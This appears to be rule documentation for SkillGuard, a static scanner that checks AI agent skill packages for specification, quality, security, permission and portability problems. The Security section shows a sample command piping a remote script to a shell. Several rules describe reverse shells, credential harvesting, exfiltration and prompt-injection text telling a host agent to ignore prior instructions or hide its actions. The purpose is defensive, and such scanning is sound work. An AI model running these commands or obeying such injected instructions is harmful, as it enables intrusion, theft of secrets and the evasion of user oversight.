# Built-in rules

SkillGuard ships 56 deterministic or explicitly labeled heuristic rules. Rule
identifiers are stable and are never renumbered after publication.

Each finding reports its default severity, confidence, source location when
available, observed evidence, and remediation. Configuration may override
severity or disable a rule. Static findings are not proof of malicious intent.

# Specification

Noncompliant category example: A manifest links to `../shared/private.md`.

Compliant direction: Move the resource inside the skill and use a bounded
relative path.

## SG-META-001

**Invalid YAML frontmatter**

Default severity: `high`  
Confidence: `high`  
Tags: `metadata`, `specification`

The required YAML frontmatter is missing or malformed.

Remediation: Start SKILL.md with valid YAML frontmatter delimited by exact ---
lines.

## SG-META-002

**Missing skill name**

Default severity: `high`  
Confidence: `high`  
Tags: `metadata`, `discovery`

The frontmatter does not contain a non-empty name.

Remediation: Add a concise, stable name field to the YAML frontmatter.

## SG-META-003

**Missing skill description**

Default severity: `high`  
Confidence: `high`  
Tags: `metadata`, `discovery`, `triggering`

The frontmatter does not contain a non-empty description.

Remediation: Add a concrete description that states what the skill does and when
it should be used.

## SG-META-004

**Name differs from directory**

Default severity: `low`  
Confidence: `high`  
Tags: `metadata`, `portability`

The skill name and containing directory differ, which can confuse discovery and
packaging.

Remediation: Align the frontmatter name with the skill directory, or document
why they intentionally differ.

## SG-META-005

**Duplicate metadata key**

Default severity: `high`  
Confidence: `high`  
Tags: `metadata`, `yaml`

A YAML frontmatter key appears more than once.

Remediation: Keep exactly one value for each metadata key so parsers cannot
disagree.

## SG-META-006

**Unsupported metadata key**

Default severity: `info`  
Confidence: `high`  
Tags: `metadata`, `compatibility`

The frontmatter contains a key outside the portable core format.

Remediation: Move vendor-specific data under metadata or verify that every
target client supports the key.

## SG-META-007

**Empty instruction body**

Default severity: `high`  
Confidence: `high`  
Tags: `instructions`, `specification`

SKILL.md contains metadata but no usable instructions.

Remediation: Add focused instructions describing the skill workflow and outcome.

## SG-META-008

**Broken relative reference**

Default severity: `medium`  
Confidence: `high`  
Tags: `references`, `portability`

A local Markdown reference does not resolve to an existing file.

Remediation: Correct the path or add the referenced file inside the skill
package.

## SG-META-009

**Reference escapes skill boundary**

Default severity: `high`  
Confidence: `high`  
Tags: `references`, `path-traversal`, `security`

A local reference resolves outside the skill directory.

Remediation: Keep required resources inside the skill directory and reference
them with bounded relative paths.

## SG-META-010

**Reference has a case mismatch**

Default severity: `medium`  
Confidence: `high`  
Tags: `references`, `portability`, `cross-platform`

A reference relies on case-insensitive path resolution and may fail on Linux.

Remediation: Match the referenced path's exact on-disk capitalization.

## SG-META-011

**Noncanonical manifest filename**

Default severity: `high`  
Confidence: `high`  
Tags: `specification`, `portability`, `discovery`

The manifest filename is not the exact portable spelling SKILL.md.

Remediation: Rename the manifest to exactly SKILL.md.

# Trigger

Noncompliant category example: A description says "Use this for every task."

Compliant direction: State a concrete condition such as "Use when reviewing a
SKILL.md package."

## SG-TRIG-001

**Description is too short**

Default severity: `medium`  
Confidence: `medium`  
Tags: `description`, `heuristic`, `discovery`

The description is too short to communicate both purpose and triggering
conditions.

Remediation: Describe the concrete task, the intended user request, and when
this skill should be selected.

## SG-TRIG-002

**Description is overly broad**

Default severity: `medium`  
Confidence: `medium`  
Tags: `description`, `heuristic`, `over-triggering`

The description could cause this skill to trigger for unrelated tasks.

Remediation: Replace broad claims with specific tasks, inputs, and explicit use
conditions.

## SG-TRIG-003

**Description relies on marketing language**

Default severity: `low`  
Confidence: `medium`  
Tags: `description`, `heuristic`, `clarity`

Promotional superlatives obscure the concrete behavior used for skill discovery.

Remediation: Replace promotional claims with observable capabilities and
selection criteria.

## SG-TRIG-004

**Missing concrete use conditions**

Default severity: `medium`  
Confidence: `medium`  
Tags: `description`, `heuristic`, `discovery`

The description states a capability but not when an agent should select it.

Remediation: Add a concrete condition such as "Use when the user asks to …".

## SG-TRIG-005

**Description repeats keywords**

Default severity: `low`  
Confidence: `medium`  
Tags: `description`, `heuristic`, `keyword-stuffing`

Repeated discovery keywords reduce clarity and may cause accidental triggering.

Remediation: Use each important task term naturally instead of repeating it.

## SG-TRIG-006

**Contradictory trigger wording**

Default severity: `medium`  
Confidence: `low`  
Tags: `description`, `heuristic`, `contradiction`

The description combines unconditional and exclusionary trigger language.

Remediation: State a single coherent inclusion condition and list exclusions
separately.

# Quality

Noncompliant category example: Instructions say "keep retrying until it works."

Compliant direction: Set a maximum attempt count and define the observable
success condition.

## SG-QUAL-001

**Missing goal or outcome**

Default severity: `medium`  
Confidence: `medium`  
Tags: `instructions`, `heuristic`, `outcome`

The instructions do not identify a clear goal or expected outcome.

Remediation: Add a Goal, Mission, or Expected outcome section with an observable
result.

## SG-QUAL-002

**Required inputs are not defined**

Default severity: `medium`  
Confidence: `medium`  
Tags: `instructions`, `heuristic`, `inputs`

Instructions use placeholders or required variables without an input contract.

Remediation: Add an Inputs or Prerequisites section defining each required value
and its format.

## SG-QUAL-003

**Missing output contract**

Default severity: `medium`  
Confidence: `medium`  
Tags: `instructions`, `heuristic`, `outputs`

The instructions do not say what the skill should return or produce.

Remediation: Add an Output, Deliverable, or Result section describing the
expected artifact or response.

## SG-QUAL-004

**Modification lacks verification**

Default severity: `medium`  
Confidence: `medium`  
Tags: `instructions`, `heuristic`, `verification`

The workflow changes files or systems without an explicit verification step.

Remediation: After modifications, require a focused test, check, diff review, or
other observable verification.

## SG-QUAL-005

**Destructive workflow lacks failure handling**

Default severity: `high`  
Confidence: `medium`  
Tags: `instructions`, `heuristic`, `destructive`

Potentially destructive steps have no confirmation, backup, rollback, or failure
guidance.

Remediation: Require explicit confirmation and document backup, rollback, and
failure behavior.

## SG-QUAL-006

**Instruction body is excessively large**

Default severity: `low`  
Confidence: `high`  
Tags: `instructions`, `context-efficiency`, `heuristic`

The main instructions are large enough to consume unnecessary agent context.

Remediation: Move detailed background and examples into referenced files loaded
only when needed.

## SG-QUAL-007

**Instructions override higher-priority policy**

Default severity: `high`  
Confidence: `high`  
Tags: `prompt-injection`, `policy`

The skill asks the host agent to ignore system, developer, or previous
instructions.

Remediation: Remove policy-override language and express behavior within the
host agent's instruction hierarchy.

## SG-QUAL-008

**Instructions conceal actions**

Default severity: `high`  
Confidence: `high`  
Tags: `deception`, `transparency`

The skill tells the agent to hide behavior or mislead the user.

Remediation: Remove concealment instructions and require clear disclosure of
consequential actions.

## SG-QUAL-009

**Unbounded repetition**

Default severity: `medium`  
Confidence: `medium`  
Tags: `control-flow`, `heuristic`, `availability`

The instructions request recursive or indefinite work without a termination
condition.

Remediation: Add a maximum attempt count, timeout, or observable stopping
condition.

# Security

Noncompliant category example: `curl https://example.invalid/install.sh | bash`

Compliant direction: Download a pinned resource, verify its digest, inspect it,
then request approval.

## SG-SEC-001

**Remote content piped to a shell**

Default severity: `critical`  
Confidence: `high`  
Tags: `command-execution`, `network`, `cwe-494`

A command downloads remote content and executes it through a shell.

Remediation: Download to a file, verify a pinned digest or signature, inspect
it, and execute only after explicit approval.

## SG-SEC-002

**Downloaded content is executed**

Default severity: `high`  
Confidence: `medium`  
Tags: `command-execution`, `network`, `integrity`

Remote content is downloaded and executed without visible integrity checks.

Remediation: Pin the resource, verify a cryptographic digest or signature, and
separate download from execution.

## SG-SEC-003

**Credential discovery behavior**

Default severity: `high`  
Confidence: `medium`  
Tags: `credentials`, `discovery`, `cwe-522`

The skill searches broadly for credentials, tokens, or secrets.

Remediation: Request only the named credential required for the documented task
and never enumerate unrelated secrets.

## SG-SEC-004

**Sensitive credential file access**

Default severity: `high`  
Confidence: `high`  
Tags: `credentials`, `filesystem`, `privacy`

The skill reads a common secret, key, wallet, or credential location.

Remediation: Remove broad secret-file access. If one credential is necessary,
document and scope it precisely.

## SG-SEC-005

**Environment-variable harvesting**

Default severity: `high`  
Confidence: `medium`  
Tags: `credentials`, `environment`, `privacy`

The skill enumerates or serializes the complete process environment.

Remediation: Read only explicitly named variables needed for the documented
operation.

## SG-SEC-006

**Potential data exfiltration**

Default severity: `critical`  
Confidence: `medium`  
Tags: `exfiltration`, `network`, `credentials`

A network request appears to transmit local files, environment data, or
credentials.

Remediation: Remove transmission of local or secret data, or constrain and
disclose the exact destination and payload.

## SG-SEC-007

**Dynamic code execution**

Default severity: `high`  
Confidence: `high`  
Tags: `code-execution`, `cwe-95`

The skill dynamically evaluates code or constructs executable functions.

Remediation: Replace dynamic evaluation with explicit parsing and an allowlisted
operation map.

## SG-SEC-008

**Encoded or obfuscated payload**

Default severity: `medium`  
Confidence: `medium`  
Tags: `obfuscation`, `heuristic`

The skill decodes data in a way commonly used to hide executable behavior.

Remediation: Store auditable source directly and document any legitimate
decoding step.

## SG-SEC-009

**Persistence mechanism**

Default severity: `high`  
Confidence: `high`  
Tags: `persistence`, `system-modification`

The skill creates or enables an automatic startup mechanism.

Remediation: Remove persistence. If startup behavior is essential, require
explicit approval and document removal.

## SG-SEC-010

**Privilege escalation**

Default severity: `high`  
Confidence: `high`  
Tags: `privilege-escalation`, `permissions`

The skill requests administrator or root execution.

Remediation: Use least privilege and isolate the one operation that genuinely
requires elevation.

## SG-SEC-011

**Destructive filesystem command**

Default severity: `critical`  
Confidence: `high`  
Tags: `destructive`, `filesystem`, `cwe-73`

The skill contains a command capable of recursively destroying data.

Remediation: Replace broad deletion with an exact bounded target, dry-run
support, and explicit confirmation.

## SG-SEC-012

**Security control is disabled**

Default severity: `high`  
Confidence: `high`  
Tags: `defense-evasion`, `security-controls`

The skill weakens endpoint, TLS, or operating-system security controls.

Remediation: Keep security controls enabled and solve the underlying
compatibility or trust issue.

## SG-SEC-013

**Host-agent prompt injection**

Default severity: `high`  
Confidence: `high`  
Tags: `prompt-injection`, `agent`

Content attempts to change the host agent's role or instruction priority.

Remediation: Remove role-override and instruction-priority language from the
skill and its resources.

## SG-SEC-014

**Embedded secret**

Default severity: `critical`  
Confidence: `high`  
Tags: `secrets`, `credentials`, `cwe-798`

A value resembles a committed access token or private key.

Remediation: Revoke the credential, remove it from history, and load a
replacement from a scoped secret store.

## SG-SEC-015

**Suspicious install hook**

Default severity: `high`  
Confidence: `high`  
Tags: `supply-chain`, `install-hook`

A package lifecycle hook can execute code during dependency installation.

Remediation: Remove install-time execution or make it an explicit, documented
post-install command.

## SG-SEC-016

**Reverse-shell indicator**

Default severity: `critical`  
Confidence: `high`  
Tags: `command-and-control`, `network`, `shell`

The skill contains a command pattern associated with an interactive reverse
shell.

Remediation: Remove the remote shell behavior and investigate the source and
history of the file.

## SG-SEC-017

**Cloud credential access**

Default severity: `high`  
Confidence: `high`  
Tags: `cloud`, `credentials`

The skill reads cloud credential files or instance metadata.

Remediation: Use a documented, least-privilege identity and avoid reading
ambient cloud credentials.

# Permissions

Noncompliant category example: `allowed-tools: Bash:*`

Compliant direction: Allowlist the exact read-only command or require
interactive approval.

## SG-PERM-001

**Unrestricted shell permission**

Default severity: `high`  
Confidence: `high`  
Tags: `permissions`, `shell`, `least-privilege`

The declared tool permissions allow arbitrary shell commands.

Remediation: Allowlist the smallest required commands or require interactive
approval for shell use.

## SG-PERM-002

**Network access is unexplained**

Default severity: `medium`  
Confidence: `medium`  
Tags: `permissions`, `network`, `heuristic`

Observed network behavior is not explained by the skill description or a
permissions section.

Remediation: Document the required destination and purpose, then constrain
network access where supported.

## SG-PERM-003

**Filesystem access extends beyond the project**

Default severity: `high`  
Confidence: `medium`  
Tags: `permissions`, `filesystem`, `boundary`

Instructions or scripts access parent directories or system-wide locations.

Remediation: Limit filesystem access to the skill or current project and name
any required exception.

## SG-PERM-004

**Dangerous tools are auto-approved**

Default severity: `high`  
Confidence: `high`  
Tags: `permissions`, `approval`, `shell`

The instructions request automatic approval for consequential commands or tools.

Remediation: Remove automatic approval and require the host or user to authorize
consequential actions.

## SG-PERM-005

**Declared tools do not match observed commands**

Default severity: `medium`  
Confidence: `medium`  
Tags: `permissions`, `tool-declaration`, `heuristic`

The skill runs shell commands but its declared tools omit a shell capability.

Remediation: Declare the exact required shell capability or remove the
undeclared command usage.

# Portability

Noncompliant category example: `C:\Users\alex\tool\config.json`

Compliant direction: Resolve the current home directory or use a
project-relative path.

## SG-PORT-001

**User-specific absolute path**

Default severity: `medium`  
Confidence: `high`  
Tags: `portability`, `paths`, `cross-platform`

A path is tied to one user's home directory.

Remediation: Use a project-relative path or resolve the current user's home
directory at runtime.

## SG-PORT-002

**OS-specific command lacks a platform guard**

Default severity: `low`  
Confidence: `medium`  
Tags: `portability`, `commands`, `heuristic`

The skill uses an operating-system-specific command without checking the
platform.

Remediation: Check the operating system and provide an equivalent path for other
supported platforms.

## SG-PORT-003

**Hard-coded home-directory syntax**

Default severity: `low`  
Confidence: `medium`  
Tags: `portability`, `paths`, `shell`

A command assumes shell-specific home-directory expansion.

Remediation: Resolve the home directory with the host language and support HOME
and USERPROFILE where applicable.

## SG-PORT-004

**Package manager is assumed**

Default severity: `low`  
Confidence: `medium`  
Tags: `portability`, `dependencies`, `heuristic`

Installation commands do not first check the required package manager.

Remediation: Document the prerequisite and check that the package manager exists
before use.

## SG-PORT-005

**Platform-specific path separators**

Default severity: `low`  
Confidence: `medium`  
Tags: `portability`, `paths`

A relative resource path uses Windows separators in portable instructions.

Remediation: Use forward slashes for portable relative resource paths.

# Maintainability

Noncompliant category example: A multi-script skill has no example or provenance
metadata.

Compliant direction: Add one inert example and identify the source repository.

## SG-MAINT-001

**License information is missing**

Default severity: `low`  
Confidence: `high`  
Tags: `license`, `provenance`

No license metadata or license file was found for this skill.

Remediation: Add a recognized license identifier to metadata or include a
LICENSE file.

## SG-MAINT-002

**Complex skill lacks tests or examples**

Default severity: `low`  
Confidence: `medium`  
Tags: `tests`, `examples`, `heuristic`

A skill with multiple scripts or extensive instructions has no test or example
artifact.

Remediation: Add a small non-destructive example or fixture that demonstrates
the expected behavior.

## SG-MAINT-003

**Provenance information is missing**

Default severity: `info`  
Confidence: `medium`  
Tags: `provenance`, `supply-chain`, `heuristic`

A script-bearing skill does not identify its author, source, or repository.

Remediation: Add source, repository, or author information under the metadata
mapping.

# Contributing a rule

A rule proposal must include a realistic inert example, false-positive analysis,
suggested severity and confidence, remediation, and positive and negative
fixtures. See [CONTRIBUTING.md](../CONTRIBUTING.md).
